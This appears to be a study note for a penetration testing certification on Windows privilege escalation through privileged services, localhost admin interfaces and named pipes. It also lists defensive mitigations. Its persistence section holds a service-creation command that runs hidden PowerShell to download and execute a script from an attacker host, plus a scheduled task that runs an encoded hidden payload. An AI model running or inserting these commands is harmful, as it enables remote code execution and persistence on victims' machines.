---
tags:
  - cpts
  - penetration-testing
  - windows-process-communication-analysis
date: "2023-10-17"
status: complete
difficulty: intermediate

---

# Windows Process Communication Analysis

> **🎯 Objective:** Understand and exploit privilege escalation opportunities through network services and inter-process communication.

---

## 📋 Overview

Process communication analysis focuses on identifying privilege escalation opportunities through running services and inter-process communication. Processes running with elevated privileges, especially those accessible via network services or named pipes, can provide direct escalation paths.

**Key Concepts:**
- Access Tokens
- Network Service Enumeration
- Named Pipes Security Analysis
- Common Attack Vectors

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
netstat -ano
```

### Service-Specific Enumeration
```bash
netstat -ano | findstr LISTENING
Get-NetTCPConnection -State Listen
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Web server running as privileged user | High | Critical |
| FileZilla Server with administrative interface on localhost | Medium | High |
| Splunk Universal Forwarder without authentication | Low | Medium |
| Named pipe with excessive permissions (Everyone group) | High | Critical |

### Misconfiguration Checklist
- [ ] Active connections (`netstat -ano`)
- [ ] Localhost services (127.0.0.1 binding)
- [ ] Process identification (`tasklist`)
- [ ] Service context (user running service)
- [ ] Web server detection (port 80, 8080, 8443)
- [ ] Administrative interfaces (non-standard ports)

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Web Server Running as Privileged User
```bash
# Identify web server process
netstat -ano | findstr :80
tasklist | findstr "[PID]"

# Deploy web shell (if write access exists)
# Execute commands as web server user
# Leverage SeImpersonatePrivilege for SYSTEM
```

### Attack Vector 2: FileZilla Server with Administrative Interface on Localhost
```bash
# Identify FileZilla admin port
netstat -ano | findstr 127.0.0.1:14147

# Connect to admin interface (no authentication)
# Extract FTP credentials
# Create FTP share at C:\ with elevated privileges
```

### Attack Vector 3: Splunk Universal Forwarder without Authentication
```bash
# Deploy malicious applications as SYSTEM
# Direct SYSTEM-level code execution
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Named pipe privilege escalation
accesschk.exe -w \pipe\* -v | findstr "Everyone"
accesschk.exe -accepteula -w \pipe\WindscribeService -v
```

### Persistence & Lateral Movement
```bash
# Create scheduled tasks or services for persistence
schtasks /create /tn "malicious" /tr "cmd /c powershell -nop -w hidden -enc [base64_encoded_payload]"
sc create malicious binPath= "%windir%\system32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -WindowStyle Hidden -Command \"IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/malware.ps1')\""
```

---

## 🗺️ Exam Mental Model

```text
Process Communication Analysis -> Network Service Enumeration -> Named Pipe Security Analysis -> Privilege Escalation Opportunities
```

> [!SUCCESS] Process Communication Rule of Thumb
> Always check for services running as privileged users and named pipes with excessive permissions.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Web server running as SYSTEM | Monitor process context and network traffic | Run web servers under non-privileged accounts |
| FileZilla Server on localhost | Network monitoring for suspicious connections to 127.0.0.1:14147 | Disable administrative interfaces or restrict access |
| Splunk Universal Forwarder without authentication | Audit configurations and monitor logs | Enable proper authentication mechanisms |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Network services running as privileged users provide direct escalation paths.
> 2. Localhost-only services often lack security controls.
> 3. Named pipes with excessive permissions enable privilege escalation.
> 4. Web servers with SeImpersonatePrivilege lead to SYSTEM access.
> 5. Default configurations frequently contain security weaknesses.
> 6. Service context matters - identify which user runs each service.

---

## 🔗 Related Topics

- [[windows-services]]
- [[named-pipes]]
- [[privilege-escalation]]

---

## 🧪 Practice

- [ ] HTB Room: ACADEMY-WINLPE-SRV01
- [ ] CTF Challenge: Web Server Priv Escalation
- [ ] Reproduce exploit manually without tools